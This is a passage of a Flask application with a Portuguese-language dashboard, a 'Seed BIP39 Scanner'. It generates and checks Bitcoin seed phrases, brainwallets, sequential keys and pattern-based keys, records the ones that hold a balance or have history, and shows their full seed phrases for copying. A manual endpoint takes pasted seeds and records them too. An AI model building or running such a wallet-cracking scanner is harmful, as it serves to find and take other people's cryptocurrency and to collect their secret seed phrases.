    return jsonify(ok=True, testadas=state["testadas"], volta_em=0)

@app.route("/api/status")
def api_status():
    return jsonify(
        running=state["running"],
        pausar_ate=state.get("pausar_ate", 0),
        agora=time.time(),
        t=state["testadas"], v=int(state["velocidade"]),
        seq=state["sequenciais"], brain=state["brainwallets"],
        pat=state["padroes"], cs=state["com_saldo"],
        ch=state.get("com_historico", 0),
        fc=state.get("famosas_checadas", 0),
        sg=state.get("seeds_geradas", 0),
        sp=state.get("seed_hist_pos", 0),
        local=(_BLOOM is not None),
        atividade=(_BLOOM_ATIV is not None),
        vazias=contar_vazias(),
    )


@app.route("/api/seeds")
def api_seeds():
    """Lista paginada pro dashboard: ordem, filtro, busca, scroll infinito."""
    ordem = request.args.get("ordem", "recente")
    filtro = request.args.get("filtro", "todos")
    busca = request.args.get("busca", "")
    try:
        offset = max(0, int(request.args.get("offset", "0")))
    except Exception:
        offset = 0
    try:
        limite = min(100, max(1, int(request.args.get("limite", "50"))))
    except Exception:
        limite = 50
    rows, total = buscar_seeds(ordem, filtro, busca, offset, limite)
    itens = []
    for r in rows:
        itens.append({
            "id": r.get("id"),
            "tipo": r.get("tipo", ""),
            "seed_frase": r.get("seed_frase", ""),
            "path_derivacao": r.get("path_derivacao", ""),
            "endereco_checado": r.get("endereco_checado", ""),
            "endereco_bc1q": r.get("endereco_bc1q", ""),
            "endereco_p2pkh": r.get("endereco_p2pkh", ""),
            "saldo_sats": r.get("saldo_sats", 0),
            "recebido_sats": r.get("recebido_sats", 0),
            "txs": r.get("txs", 0),
            "ultima_tx": r.get("ultima_tx", 0),
            "verificado_em": r.get("verificado_em", ""),
        })
    return jsonify(ok=True, itens=itens, total=total,
                   offset=offset, limite=limite,
                   tem_mais=(offset + len(itens) < total))


@app.route("/api/vazias")
def api_vazias():
    """Lista paginada das seeds VAZIAS (de padrao, sem saldo/historico)."""
    busca = request.args.get("busca", "")
    try:
        offset = max(0, int(request.args.get("offset", "0")))
    except Exception:
        offset = 0
    try:
        limite = min(100, max(1, int(request.args.get("limite", "50"))))
    except Exception:
        limite = 50
    rows, total = listar_vazias(busca, offset, limite)
    itens = [{
        "id": r.get("id"),
        "seed_frase": r.get("seed_frase", ""),
        "origem": r.get("origem", ""),
        "endereco_bc1q": r.get("endereco_bc1q", ""),
    } for r in rows]
    return jsonify(ok=True, itens=itens, total=total,
                   offset=offset, limite=limite,
                   tem_mais=(offset + len(itens) < total))

@app.route("/api/test-phrase", methods=["POST"])
def api_test_phrase():
    """Testa uma seed BIP39 manual: deriva BIP44/49/84 e checa cada endereco."""
    data = request.get_json(force=True, silent=True) or {}
    frase = " ".join((data.get("phrase", "") or "").split())
    if not frase or len(frase.split()) < 2:
        return jsonify(ok=False, msg="Cole uma seed BIP39 (12 ou 24 palavras).")
    if not _BIP39_OK:
        return jsonify(ok=False, msg="bip_utils nao disponivel no servidor.")
    enderecos = derivar_seed_bip39(frase)
    if not enderecos:
        return jsonify(ok=False, msg="Seed BIP39 invalida (checksum errado ou palavras fora do wordlist).")

    resumos = []
    saldo_total = 0
    recv_total = 0
    tx_total = 0
    for path_nome, addr in enderecos:
        _confirma_seed_e_emite(frase, path_nome, addr)
        saldo, recebido, ntx = check_balance(addr)
        saldo = saldo or 0
        recebido = recebido or 0
        ntx = ntx or 0
        resumos.append({
            "path": path_nome, "endereco": addr,
            "saldo": saldo, "recebido": recebido, "txs": ntx,
        })
        saldo_total += saldo
        recv_total += recebido
        tx_total += ntx
        time.sleep(0.4)

    return jsonify(ok=True, enderecos=resumos,
                   saldo=saldo_total, recebido=recv_total, txs=tx_total)


@app.route("/api/registros")
def api_registros():
    saldo_rows, hist_rows = listar_registros(limite=500)

    def _fmt(r):
        return {
            "id": r.get("id"),
            "tipo": r.get("tipo", "com_saldo" if r.get("saldo_sats", 0) > 0 else "com_historico"),
            "categoria": r.get("categoria", ""),
            "entrada": r.get("seed_frase", ""),
            "seed_frase": r.get("seed_frase", ""),
            "path_derivacao": r.get("path_derivacao", ""),
            "chave_hex": r.get("chave_hex", ""),
            "endereco_bc1q": r.get("endereco_bc1q", ""),
            "endereco_p2pkh": r.get("endereco_p2pkh", ""),
            "endereco_checado": r.get("endereco_checado", r.get("endereco_bc1q", "")),
            "saldo_sats": r.get("saldo_sats", 0),
            "recebido_sats": r.get("recebido_sats", 0),
            "txs": r.get("txs", 0),
            "verificado_em": r.get("verificado_em", ""),
        }

    return jsonify(ok=True,
                   registros=[_fmt(r) for r in saldo_rows],
                   historicos=[_fmt(r) for r in hist_rows])

@app.route("/api/remover", methods=["POST"])
def api_remover():
    data = request.get_json(force=True, silent=True) or {}
    rid = str(data.get("id", "")).strip()
    remover_registro_db(rid)
    return jsonify(ok=True)

@app.route("/api/reset", methods=["POST"])
def api_reset():
    state["running"] = False
    time.sleep(0.3)
    state.update(testadas=0, sequenciais=0, brainwallets=0, padroes=0,
                 com_saldo=0, com_historico=0, velocidade=0, seq_pos=1,
                 brain_pos=0, pat_ts=1230940800,
                 seeds_geradas=0, seed_scan_pos=0, seed_hist_pos=0,
                 famosas_checadas=0)
    backup_path = None
    with _reg_lock:
        try:
            con = sqlite3.connect(DB_FILE, timeout=30)
            # backup recuperavel ANTES de apagar (usa a API de backup do
            # sqlite, que lida certo com o modo WAL) - so se houver seeds.
            try:
                n = con.execute("SELECT COUNT(*) FROM seeds").fetchone()[0]
                if n > 0:
                    ts = time.strftime("%Y%m%d_%H%M%S")
                    bak = os.path.join(_DIR, "seeds_backup_%s.db" % ts)
                    dst = sqlite3.connect(bak)
                    con.backup(dst)
                    dst.close()
                    backup_path = os.path.basename(bak)
            except Exception:
                pass
            con.execute("DELETE FROM seeds")
            con.commit()
            con.close()
        except Exception:
            pass
    for f in (PROGRESS_FILE,):
        try:
            if os.path.exists(f):
                os.remove(f)
        except Exception:
            pass
    return jsonify(ok=True, backup=backup_path)

@app.route("/api/events")
def api_events():
    q = queue.Queue(maxsize=2000)
    with _subs_lock:
        _subscribers.append(q)
    def stream():
        try:
            while True:
                try:
                    evt = q.get(timeout=5)
                    yield "event: {}\ndata: {}\n\n".format(evt["type"], json.dumps(evt["data"]))
                except queue.Empty:
                    yield "event: ping\ndata: {}\n\n"
        finally:
            with _subs_lock:
                if q in _subscribers:
                    _subscribers.remove(q)
    return Response(stream(), mimetype="text/event-stream",
                    headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})


# ======================= HTML =======================

LOGIN_HTML = r"""<!DOCTYPE html>
<html lang="pt-BR">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex, nofollow, noarchive, nosnippet">
<title>Acesso restrito</title>
<style>
*,*::before,*::after{box-sizing:border-box;margin:0;padding:0}
body{background:#070b14;color:#d1d5db;font-family:system-ui,-apple-system,sans-serif;
  min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px}
.card{background:#0f1629;border:1px solid #1a2340;border-radius:12px;padding:32px 28px;
  width:100%;max-width:360px}
h1{font-size:1.1rem;color:#f3f4f6;margin-bottom:6px;text-align:center}
p.sub{font-size:.78rem;color:#6b7280;text-align:center;margin-bottom:22px}
label{display:block;font-size:.72rem;color:#6b7280;text-transform:uppercase;
  letter-spacing:.05em;margin-bottom:6px}
input{width:100%;background:#070b14;border:1px solid #1a2340;border-radius:8px;
  padding:12px 14px;color:#f3f4f6;font-size:.95rem}
input:focus{outline:none;border-color:#3b82f6}
button{width:100%;margin-top:16px;background:#3b82f6;color:#fff;border:none;
  border-radius:8px;padding:12px;font-weight:700;font-size:.9rem;cursor:pointer}
button:hover{filter:brightness(1.1)}
.erro{margin-top:14px;padding:10px 12px;background:rgba(239,68,68,.12);
  border:1px solid rgba(239,68,68,.4);border-radius:8px;color:#fca5a5;
  font-size:.8rem;text-align:center}
</style>
</head>
<body>
  <div class="card">
    <h1>Acesso restrito</h1>
    <p class="sub">Digite a senha para entrar no painel.</p>
    <form method="POST" action="/login" autocomplete="off">
      <label for="senha">Senha</label>
      <input type="password" id="senha" name="senha" autofocus autocomplete="current-password">
      <button type="submit">ENTRAR</button>
      {% if erro %}<div class="erro">{{ erro }}</div>{% endif %}
    </form>
  </div>
</body>
</html>"""


HTML = r"""<!DOCTYPE html>
<html lang="pt-BR">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex, nofollow, noarchive, nosnippet">
<link rel="icon" type="image/svg+xml" href="/favicon.svg">
<title>Seed BIP39 Scanner</title>
<style>
*,*::before,*::after{box-sizing:border-box;margin:0;padding:0}
:root{
  --bg:#070b14;--surface:#0f1629;--surface2:#131c33;--border:#1a2340;
  --text:#d1d5db;--text-dim:#6b7280;--text-bright:#f3f4f6;
  --amber:#f59e0b;--red:#ef4444;--green:#22c55e;--cyan:#06b6d4;
}
html{font-size:14px}
body{background:var(--bg);color:var(--text);font-family:system-ui,-apple-system,sans-serif;
  height:100vh;overflow:hidden}
.app{display:flex;height:100vh}

/* ===== SIDEBAR ===== */
.sidebar{width:280px;flex-shrink:0;background:var(--surface);border-right:1px solid var(--border);
  display:flex;flex-direction:column;padding:18px 16px;gap:16px;overflow-y:auto}
.brand{display:flex;align-items:center;gap:10px}
.brand-mark{width:36px;height:36px;flex-shrink:0;filter:drop-shadow(0 0 6px rgba(245,158,11,.35))}
.brand h1{font-size:1.05rem;color:var(--text-bright);font-weight:800;line-height:1.1}
.brand h1 span{background:linear-gradient(90deg,var(--amber),var(--red));
  -webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent}
#status-badge{align-self:flex-start;padding:4px 12px;border-radius:20px;font-size:.72rem;
  font-weight:600;text-transform:uppercase;letter-spacing:.05em}
.status-stopped{background:#1f2937;color:var(--text-dim)}
.status-running{background:rgba(245,158,11,.15);color:var(--amber);animation:pulse 2s infinite}
.status-found{background:rgba(34,197,94,.25);color:var(--green)}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.6}}

.stats{display:flex;flex-direction:column;gap:8px}
.stat{background:var(--surface2);border:1px solid var(--border);border-radius:8px;
  padding:10px 12px;display:flex;justify-content:space-between;align-items:center}
.stat .lbl{font-size:.72rem;color:var(--text-dim);text-transform:uppercase;letter-spacing:.04em}
.stat .val{font-size:1.1rem;font-weight:700;font-variant-numeric:tabular-nums;
  font-family:'SF Mono',Consolas,monospace}
.v-amber{color:var(--amber)}.v-cyan{color:var(--cyan)}.v-green{color:var(--green)}
.v-red{color:var(--red)}.v-dim{color:var(--text-dim)}

.ctrls{display:flex;flex-direction:column;gap:8px}
.ctrls button{padding:10px;border:none;border-radius:7px;font-weight:600;font-size:.82rem;
  cursor:pointer;transition:all .15s}
#btn-start{background:var(--amber);color:#000}#btn-start:hover{filter:brightness(1.15)}
#btn-stop{background:var(--red);color:#fff}#btn-stop:hover{filter:brightness(1.15)}
#btn-reset{background:transparent;color:var(--text-dim);border:1px solid var(--border)}
#btn-reset:hover{color:var(--text);border-color:var(--text-dim)}
.ctrls button:disabled{opacity:.4;cursor:not-allowed}

.test-box{display:flex;flex-direction:column;gap:6px}
.test-box label{font-size:.7rem;color:var(--text-dim);text-transform:uppercase;letter-spacing:.04em}
.test-box textarea{background:var(--surface2);border:1px solid var(--border);border-radius:7px;
  padding:9px 11px;color:var(--text-bright);font-size:.78rem;resize:vertical;min-height:58px;
  font-family:'SF Mono',Consolas,monospace}
.test-box textarea:focus{outline:none;border-color:var(--amber)}
#btn-test{background:var(--cyan);color:#000;border:none;border-radius:7px;padding:9px;
  font-weight:700;font-size:.8rem;cursor:pointer}
#btn-test:hover{filter:brightness(1.1)}
#test-result{font-size:.74rem;color:var(--text-dim);word-break:break-all;min-height:16px}

.side-foot{margin-top:auto;display:flex;flex-direction:column;gap:8px}
.modo-line{font-size:.68rem;color:var(--text-dim);line-height:1.4}
.modo-line b{color:var(--green)}
#btn-logout{text-align:center;background:transparent;color:var(--text-dim);
  border:1px solid var(--border);text-decoration:none;padding:8px;border-radius:6px;
  font-size:.78rem;font-weight:600}
#btn-logout:hover{color:var(--text);border-color:var(--text-dim)}

/* ===== CONTEUDO ===== */
.content{flex:1;display:flex;flex-direction:column;min-width:0}
.topbar{padding:14px 20px;border-bottom:1px solid var(--border);display:flex;
  flex-direction:column;gap:12px;background:var(--surface);flex-shrink:0}
.search{position:relative}
.search svg{position:absolute;left:12px;top:50%;transform:translateY(-50%);
  width:16px;height:16px;color:var(--text-dim);pointer-events:none}
.search input{width:100%;background:var(--surface2);border:1px solid var(--border);
  border-radius:9px;padding:11px 14px 11px 38px;color:var(--text-bright);font-size:.88rem}
.search input:focus{outline:none;border-color:var(--amber)}
.search input::placeholder{color:var(--text-dim)}

.filters{display:flex;gap:10px;flex-wrap:wrap;align-items:center}
.filter-group{display:flex;flex-direction:column;gap:3px}
.filter-group label{font-size:.64rem;color:var(--text-dim);text-transform:uppercase;letter-spacing:.04em}
.filters select{background:var(--surface2);border:1px solid var(--border);border-radius:7px;
  padding:7px 10px;color:var(--text-bright);font-size:.8rem;cursor:pointer;min-width:160px}
.filters select:focus{outline:none;border-color:var(--amber)}
.result-count{margin-left:auto;align-self:flex-end;font-size:.76rem;color:var(--text-dim)}
.result-count b{color:var(--amber)}

.tabs{display:flex;gap:2px;padding:0 20px;background:var(--surface);
  border-bottom:1px solid var(--border);flex-shrink:0}
.tab{background:transparent;border:none;border-bottom:2px solid transparent;
  color:var(--text-dim);padding:13px 18px;font-size:.84rem;font-weight:600;
  cursor:pointer;transition:all .15s}
.tab:hover{color:var(--text)}
.tab.ativa{color:var(--amber);border-bottom-color:var(--amber)}
.tab-cnt{font-size:.68rem;color:var(--text-dim);margin-left:4px}

.feed{flex:1;display:flex;flex-direction:column;min-height:0}
.feed-head{display:flex;justify-content:space-between;align-items:center;
  padding:10px 20px;border-bottom:1px solid var(--border);flex-shrink:0;
  font-size:.78rem;color:var(--text-dim)}
#feed-pausa{background:transparent;border:1px solid var(--border);color:var(--text-dim);
  border-radius:6px;padding:5px 12px;font-size:.72rem;cursor:pointer}
#feed-pausa:hover{color:var(--text);border-color:var(--text-dim)}
.feed-body{flex:1;overflow-y:auto;padding:8px 14px;font-family:'SF Mono',Consolas,monospace;
  font-size:.72rem;line-height:1.7}
.feed-linha{padding:2px 6px;border-radius:4px;white-space:nowrap;overflow:hidden;
  text-overflow:ellipsis;color:var(--text-dim)}
.feed-linha.achou{color:var(--green);background:rgba(34,197,94,.1);border-left:2px solid var(--green)}
.feed-body::-webkit-scrollbar{width:7px}
.feed-body::-webkit-scrollbar-thumb{background:var(--border);border-radius:4px}

.results{flex:1;overflow-y:auto;padding:14px 20px}
.card{background:var(--surface);border:1px solid var(--border);border-radius:10px;
  padding:14px 16px;margin-bottom:10px;position:relative}
.card.saldo{border-color:var(--red);background:rgba(239,68,68,.06)}
.card.hist{border-color:rgba(34,197,94,.3)}
.card-top{display:flex;justify-content:space-between;align-items:flex-start;gap:10px;margin-bottom:8px}
.card-val{font-size:1.1rem;font-weight:800;font-family:'SF Mono',Consolas,monospace}
.card.saldo .card-val{color:var(--red)}
.card.hist .card-val{color:var(--green)}
.card-badge{font-size:.64rem;padding:3px 8px;border-radius:12px;text-transform:uppercase;
  letter-spacing:.04em;font-weight:700;white-space:nowrap}
.badge-saldo{background:rgba(239,68,68,.15);color:var(--red)}
.badge-hist{background:rgba(34,197,94,.12);color:var(--green)}
.card-seed{font-family:'SF Mono',Consolas,monospace;font-size:.84rem;color:var(--text-bright);
  background:var(--surface2);border-radius:7px;padding:9px 11px;word-break:break-all;
  line-height:1.5;margin-bottom:8px;cursor:pointer;border-left:3px solid var(--amber)}
.card-seed:hover{background:#17213d}
.card-meta{display:flex;flex-wrap:wrap;gap:4px 16px;font-size:.7rem;color:var(--text-dim)}
.card-meta span b{color:var(--text)}
.card-remove{position:absolute;top:12px;right:12px;background:transparent;color:var(--text-dim);
  border:1px solid var(--border);border-radius:6px;padding:4px 10px;font-size:.66rem;
  cursor:pointer}
.card-remove:hover{color:var(--red);border-color:var(--red)}
.loading,.empty{text-align:center;padding:30px;color:var(--text-dim);font-size:.85rem}
.copied{position:fixed;bottom:20px;left:50%;transform:translateX(-50%);
  background:var(--green);color:#000;padding:10px 20px;border-radius:8px;font-weight:600;
  font-size:.82rem;opacity:0;transition:opacity .2s;pointer-events:none;z-index:50}
.copied.show{opacity:1}

.results::-webkit-scrollbar,.sidebar::-webkit-scrollbar{width:7px}
.results::-webkit-scrollbar-thumb,.sidebar::-webkit-scrollbar-thumb{background:var(--border);border-radius:4px}

@media(max-width:760px){
  .app{flex-direction:column;height:auto;overflow:visible}
  body{overflow:auto;height:auto}
  .sidebar{width:100%;border-right:none;border-bottom:1px solid var(--border)}
  .content{min-height:60vh}
  .filters select{min-width:120px}
}
</style>
</head>
<body>
<div class="app">

  <aside class="sidebar">
    <div class="brand">
      <svg class="brand-mark" viewBox="0 0 64 64" aria-hidden="true">
        <circle cx="27" cy="27" r="18" fill="none" stroke="url(#g)" stroke-width="5"/>
        <line x1="40" y1="40" x2="54" y2="54" stroke="url(#g)" stroke-width="6" stroke-linecap="round"/>
        <defs><linearGradient id="g" x1="0" y1="0" x2="1" y2="1">
          <stop offset="0" stop-color="#f59e0b"/><stop offset="1" stop-color="#ef4444"/>
        </linearGradient></defs>
      </svg>
      <h1>SEED BIP39<br><span>SCANNER</span></h1>
    </div>

    <span id="status-badge" class="status-stopped">Parado</span>

    <div class="stats">
      <div class="stat"><span class="lbl">Seeds geradas</span><span class="val v-amber" id="st-total">0</span></div>
      <div class="stat"><span class="lbl">Velocidade</span><span class="val v-cyan" id="st-vel">0/s</span></div>
      <div class="stat"><span class="lbl">Checadas API</span><span class="val v-dim" id="st-api">0</span></div>
      <div class="stat"><span class="lbl">Com saldo</span><span class="val v-red" id="st-found">0</span></div>
      <div class="stat"><span class="lbl">Com historico</span><span class="val v-green" id="st-hist">0</span></div>
    </div>

    <div class="ctrls">
      <button id="btn-start" onclick="startScan()">INICIAR</button>
      <button id="btn-stop" onclick="stopScan()" disabled>PARAR</button>
      <button id="btn-reset" onclick="resetScan()">ZERAR</button>
    </div>

    <a href="/seed2" style="display:block;margin-top:12px;padding:11px;text-align:center;border-radius:8px;background:#13203b;border:1px solid #2b3a5e;color:#8fd0ff;font-weight:700;text-decoration:none;letter-spacing:.03em">Ir para Seed 2</a>

    <div class="test-box">
      <label>Testar uma seed BIP39</label>
      <textarea id="test-input" placeholder="Cole 12 ou 24 palavras" spellcheck="false"></textarea>
      <button id="btn-test" onclick="testPhrase()">TESTAR</button>
      <div id="test-result"></div>
    </div>

    <div class="side-foot">
      <div class="modo-line" id="modo-line">Conferindo saldo via no local.</div>
      <a id="btn-logout" href="/logout">SAIR</a>
    </div>
  </aside>

  <main class="content">
    <div class="tabs">
      <button class="tab ativa" data-tab="encontradas" onclick="trocarAba('encontradas')">Encontradas</button>
      <button class="tab" data-tab="aovivo" onclick="trocarAba('aovivo')">Ao vivo</button>
      <button class="tab" data-tab="vazias" onclick="trocarAba('vazias')">Vazias <span id="cnt-vaz" class="tab-cnt"></span></button>
    </div>

    <div class="topbar" id="topbar-busca">
      <div class="search">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2">
          <circle cx="11" cy="11" r="7"/><line x1="16.5" y1="16.5" x2="21" y2="21" stroke-linecap="round"/>
        </svg>
        <input id="busca" type="text" placeholder="Buscar por seed, palavra ou endereco..." spellcheck="false" autocomplete="off">
      </div>
      <div class="filters" id="filtros-encontradas">
        <div class="filter-group">
          <label>Ordenar por</label>
          <select id="ordem">
            <option value="recente">Mais recentes (achadas)</option>
            <option value="antigo">Mais antigas (achadas)</option>
            <option value="sats_desc">Maior valor (sats)</option>
            <option value="sats_asc">Menor valor (sats)</option>
            <option value="tx_recente">Transacao mais recente</option>
            <option value="tx_antigo">Transacao mais antiga</option>
          </select>
        </div>
        <div class="filter-group">
          <label>Mostrar</label>
          <select id="filtro">
            <option value="todos">Todas</option>
            <option value="com_saldo">So com saldo</option>
            <option value="sem_saldo">So com historico</option>
          </select>
        </div>
        <div class="result-count" id="result-count"></div>
      </div>
    </div>

    <!-- ABA ENCONTRADAS e VAZIAS compartilham a lista -->
    <div class="results" id="results">
      <div class="loading">Carregando...</div>
    </div>

    <!-- ABA AO VIVO: feed em tempo real -->
    <div class="feed" id="feed" style="display:none">
      <div class="feed-head">
        <span id="feed-status">Mostrando as seeds sendo checadas em tempo real...</span>
        <button id="feed-pausa" onclick="togglePausaFeed()">Pausar</button>
      </div>
      <div class="feed-body" id="feed-body"></div>
    </div>
  </main>

</div>
<div class="copied" id="copied">Seed copiada!</div>

<script>
const $ = id => document.getElementById(id);
const fmt = n => Number(n||0).toLocaleString('pt-BR');
let es = null, running = false, modoLocal = false, modoAtiv = false;

// ===== LISTA PAGINADA / SCROLL INFINITO =====
let offset = 0, carregando = false, acabou = false, total = 0;
const LIMITE = 50;

function fmtData(ts){
  if(!ts) return '-';
  const d = new Date(ts*1000);
  return d.toLocaleDateString('pt-BR') + ' ' + d.toLocaleTimeString('pt-BR',{hour:'2-digit',minute:'2-digit'});
}

function cardHTML(r){
  const saldo = r.saldo_sats > 0;
  const cls = saldo ? 'saldo' : 'hist';
  const badge = saldo
    ? '<span class="card-badge badge-saldo">COM SALDO</span>'
    : '<span class="card-badge badge-hist">historico</span>';
  const valor = saldo
    ? fmt(r.saldo_sats) + ' sats <small>(' + (r.saldo_sats/1e8).toFixed(8) + ' BTC)</small>'
    : fmt(r.recebido_sats) + ' sats recebidos';
  const seed = (r.seed_frase || '').replace(/</g,'&lt;');
  const corSaldo = r.saldo_sats > 0 ? 'var(--red)' : 'var(--text-dim)';
  const saldoTxt = fmt(r.saldo_sats) + ' sats' +
    (r.saldo_sats > 0 ? ' (' + (r.saldo_sats/1e8).toFixed(8) + ' BTC)' : '');
  return '<div class="card ' + cls + '" data-id="' + r.id + '">' +
    '<button class="card-remove" onclick="remover(' + r.id + ',event)">remover</button>' +
    '<div class="card-top"><div class="card-val">' + valor + '</div>' + badge + '</div>' +
    '<div class="card-seed" title="clique pra copiar" onclick="copiar(this)">' + seed + '</div>' +
    '<div class="card-meta">' +
      '<span>Derivacao: <b>' + (r.path_derivacao||'-') + '</b></span>' +
      '<span>Txs: <b>' + fmt(r.txs) + '</b></span>' +
      '<span>Ultima tx: <b>' + fmtData(r.ultima_tx) + '</b></span>' +
      '<span>Endereco: <b>' + (r.endereco_checado||'-') + '</b></span>' +
      '<span>Achada em: <b>' + (r.verificado_em||'-') + '</b></span>' +
    '</div>' +
    '<div style="margin-top:8px;padding-top:8px;border-top:1px solid var(--border);' +
      'font-size:.82rem;font-weight:700;color:' + corSaldo + '">' +
      'SALDO ATUAL: ' + saldoTxt + '</div>' +
    '</div>';
}

let abaAtual = 'encontradas';

function trocarAba(nome){
  abaAtual = nome;
  document.querySelectorAll('.tab').forEach(t=>{
    t.classList.toggle('ativa', t.dataset.tab === nome);
  });
  const ehVivo = nome === 'aovivo';
  $('feed').style.display = ehVivo ? 'flex' : 'none';
  $('results').style.display = ehVivo ? 'none' : 'block';
  $('topbar-busca').style.display = ehVivo ? 'none' : 'flex';
  // filtros de ordenacao so fazem sentido na aba Encontradas
  $('filtros-encontradas').style.display = (nome === 'encontradas') ? 'flex' : 'none';
  if(!ehVivo) recarregar();
}

function recarregar(){
  offset = 0; acabou = false; total = 0;
  $('results').innerHTML = '<div class="loading">Carregando...</div>';
  carregarMais(true);
}

function carregarMais(reset){
  if(carregando || acabou || abaAtual === 'aovivo') return;
  carregando = true;
  const busca = encodeURIComponent($('busca').value.trim());
  let url;
  if(abaAtual === 'vazias'){
    url = '/api/vazias?busca=' + busca + '&offset=' + offset + '&limite=' + LIMITE;
  } else {
    const ordem = $('ordem').value, filtro = $('filtro').value;
    url = '/api/seeds?ordem=' + ordem + '&filtro=' + filtro + '&busca=' + busca +
          '&offset=' + offset + '&limite=' + LIMITE;
  }
  fetch(url).then(r=>r.json()).then(d=>{
    if(!d.ok){ carregando=false; return; }
    total = d.total;
    $('result-count').innerHTML = '<b>' + fmt(total) + '</b> resultado' + (total===1?'':'s');
    const box = $('results');
    if(reset) box.innerHTML = '';
    if(d.itens.length === 0 && offset === 0){
      box.innerHTML = '<div class="empty">' +
        (abaAtual === 'vazias' ? 'Nenhuma seed vazia guardada ainda.' : 'Nenhuma seed encontrada com esses filtros ainda.') +
        '</div>';
      acabou = true; carregando = false; return;
    }
    const render = abaAtual === 'vazias' ? cardVaziaHTML : cardHTML;
    box.insertAdjacentHTML('beforeend', d.itens.map(render).join(''));
    offset += d.itens.length;
    if(!d.tem_mais) acabou = true;
    carregando = false;
  }).catch(()=>{ carregando=false; });
}

function cardVaziaHTML(r){
  const seed = (r.seed_frase || '').replace(/</g,'&lt;');
  return '<div class="card hist">' +
    '<div class="card-top"><div class="card-val" style="font-size:.85rem;color:var(--text-dim)">' +
      (r.origem || 'padrao') + '</div>' +
      '<span class="card-badge badge-hist" style="background:rgba(107,114,128,.2);color:var(--text-dim)">sem saldo/historico</span></div>' +
    '<div class="card-seed" title="clique pra copiar" onclick="copiar(this)">' + seed + '</div>' +
    '<div class="card-meta"><span>Endereco: <b>' + (r.endereco_bc1q||'-') + '</b></span></div>' +
    '</div>';
}

// ===== FEED AO VIVO =====
let feedPausado = false;
const FEED_MAX = 200;
function togglePausaFeed(){
  feedPausado = !feedPausado;
  $('feed-pausa').textContent = feedPausado ? 'Retomar' : 'Pausar';
}
function feedLinha(d){
  if(abaAtual !== 'aovivo' || feedPausado) return;
  const el = document.createElement('div');
  const achou = (d.saldo > 0) || (d.recv > 0) || (d.txs > 0);
  el.className = 'feed-linha' + (achou ? ' achou' : '');
  const addr = d.bc1q ? d.bc1q.substring(0,14) + '...' + d.bc1q.substring(d.bc1q.length-4) : '';
  const seedCurta = (d.seed_frase||'').split(' ').slice(0,4).join(' ') + '...';
  el.textContent = seedCurta + '  ->  ' + addr + (achou ? ('  [' + fmt(d.recv||d.saldo||0) + ' sats]') : '  0');
  const body = $('feed-body');
  body.appendChild(el);
  if(body.children.length > FEED_MAX) body.removeChild(body.firstChild);
  body.scrollTop = body.scrollHeight;
}

$('results').addEventListener('scroll', function(){
  const el = this;
  if(el.scrollTop + el.clientHeight >= el.scrollHeight - 300) carregarMais(false);
});
$('ordem').addEventListener('change', recarregar);
$('filtro').addEventListener('change', recarregar);
let buscaTimer = null;
$('busca').addEventListener('input', function(){
  clearTimeout(buscaTimer);
  buscaTimer = setTimeout(recarregar, 350);
});

function copiar(el){
  const txt = el.textContent;
  navigator.clipboard.writeText(txt).then(()=>{
    const c = $('copied'); c.classList.add('show');
    setTimeout(()=>c.classList.remove('show'), 1200);
  });
}
function remover(id, ev){
  ev.stopPropagation();
  if(!confirm('Remover esta seed do registro?')) return;
  fetch('/api/remover', {method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({id:id})}).then(()=>{
      const c = document.querySelector('.card[data-id="' + id + '"]');
      if(c) c.remove();
    });
}

// ===== CONTROLES =====
function startScan(){
  fetch('/api/start',{method:'POST'}).then(r=>r.json()).then(d=>{
    if(!d.ok) return;
    running = true; setRunUI(true);
  });
}
function stopScan(){
  fetch('/api/stop',{method:'POST'}).then(()=>{ running=false; setRunUI(false); });
}
function resetScan(){
  var r = prompt('ATENCAO: isto APAGA todas as seeds encontradas e zera os contadores. Um backup e salvo antes, mas nao faca isto por acidente.\n\nPara confirmar, digite a palavra ZERAR (em maiusculas):');
  if(r !== 'ZERAR'){ if(r !== null) alert('Cancelado: a palavra nao confere. Nada foi apagado.'); return; }
  fetch('/api/reset',{method:'POST'}).then(r=>r.json()).then(d=>{
    ['st-total','st-api','st-found','st-hist'].forEach(i=>$(i).textContent='0');
    $('st-vel').textContent='0/s';
    if(d && d.backup) alert('Zerado. Backup das seeds salvo em: ' + d.backup);
    recarregar();
  });
}
function setRunUI(on){
  $('status-badge').textContent = on ? 'Rodando' : 'Parado';
  $('status-badge').className = on ? 'status-running' : 'status-stopped';
  $('btn-start').disabled = on;
  $('btn-stop').disabled = !on;
}
function testPhrase(){
  const frase = $('test-input').value.trim();
  if(!frase){ $('test-input').focus(); return; }
  $('test-result').textContent = 'Testando (BIP44/49/84)...';
  fetch('/api/test-phrase',{method:'POST',headers:{'Content-Type':'application/json'},
    body: JSON.stringify({phrase:frase})}).then(r=>r.json()).then(d=>{
      if(!d.ok){ $('test-result').textContent = d.msg||'Erro'; return; }
      if(d.saldo > 0) $('test-result').innerHTML = '<b style="color:var(--red)">COM SALDO: ' + fmt(d.saldo) + ' sats!</b>';
      else if(d.txs > 0) $('test-result').innerHTML = 'Ja usada: ' + fmt(d.recebido) + ' sats em ' + d.txs + ' tx (saldo 0)';
      else $('test-result').textContent = 'Nunca usada em nenhuma das 3 derivacoes.';
      recarregar();
    });
}

// ===== STATS AO VIVO (SSE) =====
function aplicarStats(d){
  $('st-total').textContent = fmt(d.sg);
  $('st-vel').textContent = fmt(d.v) + '/s';
  $('st-api').textContent = fmt(d.fc);
  $('st-found').textContent = fmt(d.cs);
  $('st-hist').textContent = fmt(d.ch);
  modoLocal = !!d.local; modoAtiv = !!d.atividade;
  if($('cnt-vaz')) $('cnt-vaz').textContent = d.vazias ? '(' + fmt(d.vazias) + ')' : '';
  let m = modoLocal ? 'Saldo conferido no <b>no local</b>.' : 'Saldo via API.';
  m += modoAtiv ? ' Filtro de atividade (6 meses) <b>carregado</b>.' : ' Filtro de atividade gerando...';
  $('modo-line').innerHTML = m;
}
function connectSSE(){
  if(es) es.close();
  es = new EventSource('/api/events');
  es.addEventListener('stats', e=>{
    const d = JSON.parse(e.data);
    if(!running){ running=true; setRunUI(true); }
    aplicarStats(d);
  });
